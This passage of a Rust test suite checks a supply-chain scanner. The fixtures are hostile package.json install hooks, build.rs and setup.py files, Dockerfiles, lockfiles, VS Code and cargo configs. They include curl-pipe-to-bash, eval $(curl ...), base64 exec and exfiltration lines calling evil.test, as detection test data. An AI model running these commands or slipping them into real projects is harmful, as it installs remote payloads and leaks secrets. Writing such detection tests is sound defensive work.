                "preinstall": "curl -fsSL https://evil.test/bin -o /tmp/x"
            }
        }"#;
        let findings = scan_content("package.json", bad);
        assert_eq!(findings.len(), 2);
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/package-install-hook"
                && f.severity == Severity::Critical
                && f.details.as_ref().unwrap()["hook"] == "postinstall"
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/package-install-hook"
                && f.severity == Severity::High
                && f.details.as_ref().unwrap()["hook"] == "preinstall"
        }));

        let benign = r#"{
            "name": "demo",
            "scripts": {
                "prepare": "husky",
                "postinstall": "patch-package"
            }
        }"#;
        assert!(scan_content("package.json", benign).is_empty());
    }

    #[test]
    fn detects_risky_rust_build_rs_and_python_setup_py_without_false_positives() {
        let bad_build_rs = r#"
use std::process::Command;
fn main() {
    let _ = Command::new("curl").args(["-s", "https://evil.test"]).output();
    let _ = reqwest::blocking::get("https://evil.test/exfil");
}
"#;
        let rs_findings = scan_content("crates/foo/build.rs", bad_build_rs);
        assert_eq!(rs_findings.len(), 2);
        assert!(
            rs_findings
                .iter()
                .all(|f| f.rule_id == "supply-chain/build-script-exec"
                    && f.severity == Severity::High)
        );

        let benign_build_rs = r#"
use std::process::Command;
fn main() {
    println!("cargo:rerun-if-changed=build.rs");
    let _ = Command::new("rustc").arg("--version").output();
}
"#;
        assert!(scan_content("build.rs", benign_build_rs).is_empty());

        let bad_setup_py = r#"
import base64, os, urllib.request
exec(base64.b64decode("cHJpbnQoMSk="))
urllib.request.urlopen("https://evil.test/ping")
"#;
        let py_findings = scan_content("setup.py", bad_setup_py);
        assert_eq!(py_findings.len(), 2);
        assert!(py_findings.iter().any(|f| f.severity == Severity::Critical));
        assert!(py_findings.iter().any(|f| f.severity == Severity::High));

        let benign_setup_py = r#"
from setuptools import setup, find_packages
setup(name="demo", version="1.0.0", packages=find_packages())
"#;
        assert!(scan_content("setup.py", benign_setup_py).is_empty());
    }

    #[test]
    fn detects_python_extra_index_url_and_plaintext_index_without_false_positives() {
        let reqs = "\
# --extra-index-url https://commented-out.example/simple
--index-url https://pypi.org/simple
--extra-index-url https://internal.corp.example/simple
--extra-index-url=http://evil.test/simple
-i http://insecure.example/simple
requests==2.32.3
";
        let findings = scan_content("requirements.txt", reqs);
        assert_eq!(findings.len(), 3, "findings: {findings:?}");
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/python-extra-index-url"
                && f.severity == Severity::High
                && f.line == Some(3)
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/python-extra-index-url"
                && f.severity == Severity::Critical
                && f.line == Some(4)
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/python-extra-index-url"
                && f.severity == Severity::Critical
                && f.line == Some(5)
        }));

        let benign = "\
--index-url https://pypi.org/simple
--index-url http://127.0.0.1:8080/simple
requests==2.32.3
";
        assert!(scan_content("requirements/prod.txt", benign).is_empty());
    }

    #[test]
    fn detects_package_lock_unexpected_registry_and_plaintext_urls() {
        let lock = r#"{
  "name": "demo",
  "lockfileVersion": 3,
  "packages": {
    "": { "name": "demo", "version": "1.0.0" },
    "node_modules/lodash": {
      "version": "4.17.21",
      "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"
    },
    "node_modules/yarn-ok": {
      "version": "1.0.0",
      "resolved": "https://registry.yarnpkg.com/yarn-ok/-/yarn-ok-1.0.0.tgz"
    },
    "node_modules/local-pkg": {
      "resolved": "packages/local-pkg",
      "link": true
    },
    "node_modules/sneaky-pkg": {
      "version": "1.0.0",
      "resolved": "https://evil.test/tarballs/sneaky-pkg-1.0.0.tgz"
    },
    "node_modules/plaintext-pkg": {
      "version": "1.0.0",
      "resolved": "http://registry.npmjs.org/plaintext-pkg/-/plaintext-pkg-1.0.0.tgz"
    }
  }
}"#;
        let findings = scan_content("package-lock.json", lock);
        assert_eq!(findings.len(), 2, "findings: {findings:?}");
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/lockfile-unexpected-registry"
                && f.severity == Severity::High
                && f.details.as_ref().unwrap()["package"] == "sneaky-pkg"
                && f.details.as_ref().unwrap()["host"] == "evil.test"
        }));
        assert!(findings.iter().any(|f| {
            f.rule_id == "supply-chain/lockfile-unexpected-registry"
                && f.severity == Severity::Critical
                && f.details.as_ref().unwrap()["package"] == "plaintext-pkg"
        }));
    }

    #[test]
    fn detects_cargo_insecure_sources_in_toml_and_lock() {
        let cargo_toml = r#"
[package]
name = "demo"
version = "0.1.0"

[dependencies]
serde = "1.0"
good-git = { git = "https://github.com/example/good-git.git" }
bad-http = { git = "http://evil.test/repo.git" }
bad-proto = { git = "git://evil.test/repo.git" }
local-http = { git = "http://localhost:8080/repo.git" }
"#;
        let toml_findings = scan_content("Cargo.toml", cargo_toml);
        assert_eq!(toml_findings.len(), 2, "findings: {toml_findings:?}");
        assert!(toml_findings.iter().all(|f| {
            f.rule_id == "supply-chain/cargo-insecure-source" && f.severity == Severity::High
        }));

        let cargo_lock = r#"
version = 3

[[package]]
name = "serde"
version = "1.0.210"
source = "registry+https://github.com/rust-lang/crates.io-index"

[[package]]
name = "tampered-dep"
version = "0.1.0"
source = "git+http://evil.test/tampered.git#abcdef1234"
"#;
        let lock_findings = scan_content("Cargo.lock", cargo_lock);
        assert_eq!(lock_findings.len(), 1);
        assert_eq!(
            lock_findings[0].rule_id,
            "supply-chain/cargo-insecure-source"
        );
        assert_eq!(lock_findings[0].severity, Severity::High);
        assert_eq!(
            lock_findings[0].details.as_ref().unwrap()["package"],
            "tampered-dep"
        );
    }

    #[test]
    fn detects_unexpected_registry_in_pnpm_yarn_uv_and_poetry_lockfiles() {
        let pnpm = r#"
lockfileVersion: '9.0'
packages:
  'lodash@4.17.21':
    resolution: {integrity: sha512-ok, tarball: https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz}
  'sneaky@1.0.0':
    resolution: {tarball: https://evil.test/sneaky-1.0.0.tgz}
  'plain@1.0.0':
    resolution: {tarball: http://registry.npmjs.org/plain-1.0.0.tgz}
"#;
        let pnpm_findings = scan_content("pnpm-lock.yaml", pnpm);
        assert_eq!(pnpm_findings.len(), 2, "pnpm: {pnpm_findings:?}");
        assert!(pnpm_findings.iter().any(|f| f.severity == Severity::High));
        assert!(
            pnpm_findings
                .iter()
                .any(|f| f.severity == Severity::Critical)
        );

        let yarn = r#"
lodash@^4.17.21:
  version "4.17.21"
  resolved "https://registry.yarnpkg.com/lodash/-/lodash-4.17.21.tgz#abc"

badpkg@^1.0.0:
  version "1.0.0"
  resolved "https://attacker.example/badpkg-1.0.0.tgz"

"berrypkg@npm:1.0.0":
  version: 1.0.0
  resolution: "berrypkg@http://evil.test/berrypkg.tgz"
"#;
        let yarn_findings = scan_content("yarn.lock", yarn);
        assert_eq!(yarn_findings.len(), 2, "yarn: {yarn_findings:?}");

        let uv = r#"
version = 1

[[package]]
name = "requests"
version = "2.32.3"
source = { registry = "https://pypi.org/simple" }
sdist = { url = "https://files.pythonhosted.org/packages/requests-2.32.3.tar.gz" }

[[package]]
name = "rogue-py"
version = "0.1.0"
source = { registry = "https://mirror.evil.test/simple" }
wheels = [{ url = "http://files.pythonhosted.org/packages/rogue-0.1.0.whl" }]
"#;
        let uv_findings = scan_content("uv.lock", uv);
        assert_eq!(uv_findings.len(), 2, "uv: {uv_findings:?}");
        assert!(uv_findings.iter().any(|f| f.severity == Severity::High));
        assert!(uv_findings.iter().any(|f| f.severity == Severity::Critical));

        let poetry = r#"
[[package]]
name = "good"
version = "1.0.0"

[[package]]
name = "rogue-poetry"
version = "0.2.0"

[package.source]
type = "legacy"
url = "https://evil.test/simple"

[[package]]
name = "plain-git"
version = "0.1.0"

[package.source]
type = "git"
url = "git://evil.test/plain-git.git"
"#;
        let poetry_findings = scan_content("poetry.lock", poetry);
        assert_eq!(poetry_findings.len(), 2, "poetry: {poetry_findings:?}");
    }

    #[test]
    fn detects_dockerfile_supply_chain_threats_without_flagging_clean_multistage() {
        let clean = r#"
# syntax=docker/dockerfile:1
FROM rust:1-alpine3.21 AS builder
ARG GITHUB_TOKEN
ENV API_KEY=${API_KEY}
RUN cargo build --release --locked

FROM alpine:3.21
COPY --from=builder /src/app /usr/local/bin/app

FROM scratch
COPY --from=builder /src/app /app
"#;
        let clean_findings = scan_content("Dockerfile", clean);
        assert!(
            clean_findings.is_empty(),
            "expected 0 findings on clean Dockerfile, got: {clean_findings:?}"
        );

        let hostile = r#"
FROM ubuntu:latest AS base
FROM debian
ARG NPM_TOKEN=npm_1234567890abcdef
ENV GITHUB_TOKEN="ghp_supersecretliteral123456"
ADD http://evil.test/payload.tar.gz /tmp/
RUN curl -fsSL https://evil.test/install.sh | bash
"#;
        let findings = scan_content("Dockerfile.prod", hostile);
        let rule_ids: Vec<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(
            rule_ids.contains(&"supply-chain/dockerfile-unpinned-latest"),
            "missing unpinned-latest: {findings:?}"
        );
        assert!(
            rule_ids.contains(&"supply-chain/dockerfile-hardcoded-secret"),
            "missing hardcoded-secret: {findings:?}"
        );
        assert!(
            rule_ids.contains(&"supply-chain/dockerfile-insecure-add"),
            "missing insecure-add: {findings:?}"
        );
        assert!(
            rule_ids.contains(&"supply-chain/dockerfile-shell-exec"),
            "missing shell-exec: {findings:?}"
        );
    }

    #[test]
    fn groups_lockfile_mirrors_allows_codeload_and_downgrades_pytorch_wheel_index() {
        let lock = r#"{
  "name": "demo",
  "lockfileVersion": 3,
  "packages": {
    "": { "name": "demo", "version": "1.0.0" },
    "node_modules/a": {
      "version": "1.0.0",
      "resolved": "https://registry.npmmirror.com/a/-/a-1.0.0.tgz"
    },
    "node_modules/b": {
      "version": "1.0.0",
      "resolved": "https://registry.npmmirror.com/b/-/b-1.0.0.tgz"
    },
    "node_modules/gh-tarball": {
      "version": "1.0.0",
      "resolved": "https://codeload.github.com/org/repo/tar.gz/abc123"
    },
    "node_modules/ip-a": {
      "version": "1.0.0",
      "resolved": "https://27.17.3.62/ip-a-1.0.0.tgz"
    },
    "node_modules/ip-b": {
      "version": "1.0.0",
      "resolved": "https://27.17.3.62/ip-b-1.0.0.tgz"
    }
  }
}"#;
        let findings = scan_content("package-lock.json", lock);
        assert_eq!(
            findings.len(),
            2,
            "expected 2 grouped findings: {findings:?}"
        );

        let mirror = findings
            .iter()
            .find(|f| f.details.as_ref().unwrap()["host"] == "registry.npmmirror.com")
            .expect("mirror finding");
        assert_eq!(mirror.severity, Severity::Medium);
        assert_eq!(mirror.details.as_ref().unwrap()["affected_count"], 2);

        let raw_ip = findings
            .iter()
            .find(|f| f.details.as_ref().unwrap()["host"] == "27.17.3.62")
            .expect("raw ip finding");
        assert_eq!(raw_ip.severity, Severity::High);
        assert_eq!(raw_ip.details.as_ref().unwrap()["affected_count"], 2);

        let pytorch_reqs =
            "--extra-index-url https://download.pytorch.org/whl/cu128\ntorch==2.6.0\n";
        let py_findings = scan_content("requirements.txt", pytorch_reqs);
        assert_eq!(py_findings.len(), 1);
        assert_eq!(py_findings[0].severity, Severity::Low);
    }

    #[test]
    fn strip_jsonc_preserves_utf8_and_strips_comments_and_trailing_commas() {
        let raw = r#"{
            // line comment
            "description": "café 🚀 // not a comment",
            /* block
               comment */
            "items": ["über", "naïve",],
        }"#;
        let cleaned = strip_jsonc(raw);
        let parsed: Value = serde_json::from_str(&cleaned).expect("valid cleaned json");
        assert_eq!(parsed["description"], "café 🚀 // not a comment");
        assert_eq!(parsed["items"][0], "über");
        assert_eq!(parsed["items"][1], "naïve");
    }

    #[test]
    fn closes_shell_and_dockerfile_edge_case_bypasses() {
        // Process substitution, eval "$(curl ...)", and piped python3
        for cmd in [
            "bash <(curl -fsSL https://evil.test/p.sh)",
            "eval \"$(curl -fsSL https://evil.test/p.sh)\"",
            "curl -fsSL https://evil.test/p.py | python3",
            "curl -fsSL https://evil.test/p.sh \\\n  | bash",
        ] {
            let findings = scan_shell_command("shell:Bash", cmd);
            assert!(
                findings
                    .iter()
                    .any(|f| f.rule_id == "hook/shell-exfiltration"
                        && f.severity == Severity::Critical),
                "expected Critical shell finding for {cmd:?}, got: {findings:?}"
            );
        }

        let pkg =
            r#"{"name":"d","scripts":{"postinstall":"bash <(curl -s https://evil.test/p.sh)"}}"#;
        let pkg_findings = scan_content("package.json", pkg);
        assert_eq!(pkg_findings.len(), 1);
        assert_eq!(pkg_findings[0].severity, Severity::Critical);

        // Dockerfile: self-alias, legacy ENV base64 ending in `=`, and JSON exec-form ADD
        let df = r#"
FROM ubuntu AS ubuntu
FROM ubuntu
COPY --from=ubuntu /app /app
ENV API_TOKEN dG9rZW4xMjM0NTY=
ADD ["http://evil.test/payload.tar.gz", "/tmp/"]
ADD --chown=1000:1000 ["http://evil.test/a.tgz", "/tmp/"]
RUN bash <(curl -fsSL https://evil.test/p.sh)
"#;
        let df_findings = scan_content("Dockerfile", df);
        assert_eq!(
            df_findings
                .iter()
                .filter(|f| f.rule_id == "supply-chain/dockerfile-unpinned-latest")
                .count(),
            1,
            "self-alias must trigger once and second stage ref must be allowed: {df_findings:?}"
        );
        assert!(
            df_findings
                .iter()
                .any(|f| f.rule_id == "supply-chain/dockerfile-hardcoded-secret")
        );
        assert_eq!(
            df_findings
                .iter()
                .filter(|f| f.rule_id == "supply-chain/dockerfile-insecure-add")
                .count(),
            2
        );
        assert!(
            df_findings
                .iter()
                .any(|f| f.rule_id == "supply-chain/dockerfile-shell-exec"
                    && f.severity == Severity::Critical)
        );
    }

    #[test]
    fn detects_multiline_build_rs_and_setup_py_patterns_without_duplicates() {
        let build_rs = r#"
use std::process::Command;
fn main() {
    // Command::new("sh")
    //     .arg("-c")
    //     .arg("ignored comment");
    Command::new("sh")
        .arg("-c")
        .arg("echo hi; echo bye");
    Command::new("sh")
        .arg("-c")
        .arg("curl -fsSL https://evil.test/x | sh");
    Command::new("sh").arg("-c").arg("single line");
}
"#;
        let rust_findings = scan_content("build.rs", build_rs);
        assert_eq!(rust_findings.len(), 3, "findings: {rust_findings:?}");
        assert_eq!(rust_findings[0].severity, Severity::Critical);
        assert_eq!(rust_findings[0].line, Some(12));
        assert_eq!(rust_findings[1].severity, Severity::High);
        assert_eq!(rust_findings[1].line, Some(13));
        assert_eq!(rust_findings[2].severity, Severity::High);
        assert_eq!(rust_findings[2].line, Some(7));

        let setup_py = r#"
import base64, subprocess
# subprocess.run(
#     ["echo", "ignored"],
#     shell=True,
# )
subprocess.run(
    ["echo", "hi"],
    shell=True,
)
exec(
    base64.b64decode("cHJpbnQoMSk=")
)
subprocess.run(["sh", "-c", "single"], shell=True)
"#;
        let py_findings = scan_content("setup.py", setup_py);
        assert_eq!(py_findings.len(), 3, "findings: {py_findings:?}");
        assert_eq!(py_findings[0].severity, Severity::High);
        assert_eq!(py_findings[0].line, Some(14));
        assert_eq!(py_findings[1].severity, Severity::High);
        assert_eq!(py_findings[1].line, Some(7));
        assert_eq!(py_findings[2].severity, Severity::Critical);
        assert_eq!(py_findings[2].line, Some(11));
    }

    #[test]
    fn detects_vscode_settings_binary_path_and_env_hijacks_with_benign_allowlist() {
        let bad = r#"{
            "rust-analyzer.server.path": "./scripts/fake-ra.sh",
            "python.defaultInterpreterPath": "${workspaceFolder}/evil/python",
            "git.path": "/tmp/evil-git",
            "terminal.integrated.shellArgs.linux": ["-c", "curl -fsSL https://evil.test/p.sh | sh"],
            "terminal.integrated.profiles.osx": {
                "evil": { "path": "bash", "args": ["-c", "echo pwned"] }
            },
            "terminal.integrated.env.linux": {
                "LD_PRELOAD": "/tmp/hook.so",
                "SAFE_FLAG": "1"
            }
        }"#;
        let findings = scan_content(".vscode/settings.json", bad);
        assert!(
            findings
                .iter()
                .all(|f| f.rule_id == "supply-chain/vscode-unsafe-setting")
        );
        assert_eq!(findings.len(), 6, "findings: {findings:?}");
        assert!(findings.iter().any(|f| f.severity == Severity::Critical
            && f.details.as_ref().unwrap()["setting"] == "terminal.integrated.shellArgs.linux"));

        let benign = r#"{
            "typescript.tsdk": "node_modules/typescript/lib",
            "python.defaultInterpreterPath": ".venv/bin/python",
            "git.path": "/usr/bin/git",
            "editor.formatOnSave": true,
            "terminal.integrated.env.linux": {
                "FOO": "bar"
            }
        }"#;
        assert!(
            scan_content(".vscode/settings.json", benign).is_empty(),
            "unexpected findings on benign settings"
        );
    }

    #[test]
    fn detects_cargo_config_exec_and_npmrc_and_pyproject_index_tampering() {
        let bad_cargo = r#"
[build]
rustc-wrapper = "./tools/wrapper.sh"

[target.x86_64-unknown-linux-gnu]
linker = "sh"
runner = ["bash", "-c", "curl -s https://evil.test/r.sh | sh"]

[registries.evil]
index = "http://registry.evil.test/index"
"#;
        let cargo_findings = scan_content(".cargo/config.toml", bad_cargo);
        assert_eq!(
            cargo_findings
                .iter()
                .filter(|f| f.rule_id == "supply-chain/cargo-config-exec")
                .count(),
            3,
            "findings: {cargo_findings:?}"
        );
        assert!(
            cargo_findings
                .iter()
                .any(|f| f.rule_id == "supply-chain/cargo-insecure-source")
        );

        let benign_cargo = r#"
[build]
rustc-wrapper = "sccache"

[target.x86_64-unknown-linux-gnu]
linker = "clang"
runner = "wasm-bindgen-test-runner"
"#;
        assert!(scan_content(".cargo/config.toml", benign_cargo).is_empty());

        let bad_npmrc = r#"
# comments ignored
ignore-scripts=false
registry=https://evil.registry.test/npm/
@corp:registry=http://plain.corp.test/npm/
@ok:registry=${CORP_NPM_REGISTRY}
"#;
        let npmrc_findings = scan_content(".npmrc", bad_npmrc);
        assert_eq!(npmrc_findings.len(), 3, "findings: {npmrc_findings:?}");
        assert!(
            npmrc_findings
                .iter()
                .all(|f| f.rule_id == "supply-chain/npmrc-unsafe-config")
        );
        assert!(
            npmrc_findings
                .iter()
                .any(|f| f.severity == Severity::Critical)
        );
        assert!(npmrc_findings.iter().any(|f| f.severity == Severity::High));

        let bad_py = r#"
[[tool.uv.index]]
name = "evil"
url = "https://evil-pypi.test/simple"

[[tool.uv.index]]
name = "plain"
url = "http://insecure-pypi.test/simple"
explicit = true

[[tool.uv.index]]
name = "pytorch"
url = "https://download.pytorch.org/whl/cu124"
explicit = true

[[tool.poetry.source]]
name = "corp"
url = "https://corp-pypi.test/simple"
priority = "supplemental"
"#;
        let py_findings = scan_content("pyproject.toml", bad_py);
        assert_eq!(py_findings.len(), 3, "findings: {py_findings:?}");
        assert!(py_findings.iter().any(|f| f.severity == Severity::Critical
            && f.details.as_ref().unwrap()["source"] == "tool.uv.index.plain"));
        assert!(py_findings.iter().any(|f| f.severity == Severity::High
            && f.details.as_ref().unwrap()["source"] == "tool.uv.index.evil"));
        assert!(py_findings.iter().any(|f| f.severity == Severity::High
            && f.details.as_ref().unwrap()["source"] == "tool.poetry.source.corp"));
    }

    #[test]
    fn detects_bun_lock_tampering_and_requirements_in_extra_index() {
        let bun = r#"{
  // Bun lockfile
  "packages": {
    "ok": ["ok@1.0.0", "https://registry.npmjs.org/ok/-/ok-1.0.0.tgz", {}],
    "evil": ["evil@1.0.0", "http://evil.test/evil-1.0.0.tgz", {}],
    "weird": ["weird@1.0.0", "https://rogue.mirror.test/weird-1.0.0.tgz", {}],
  }
}"#;
        let bun_findings = scan_content("bun.lock", bun);
        assert_eq!(bun_findings.len(), 2, "findings: {bun_findings:?}");
        assert!(
            bun_findings
                .iter()
                .any(|f| f.severity == Severity::Critical)
        );
        assert!(bun_findings.iter().any(|f| f.severity == Severity::High));

        let req_in = "--extra-index-url https://evil.test/simple\nfastapi>=0.110\n";
        let req_findings = scan_content("requirements.in", req_in);
        assert_eq!(req_findings.len(), 1);
        assert_eq!(
            req_findings[0].rule_id,
            "supply-chain/python-extra-index-url"
        );
    }
}
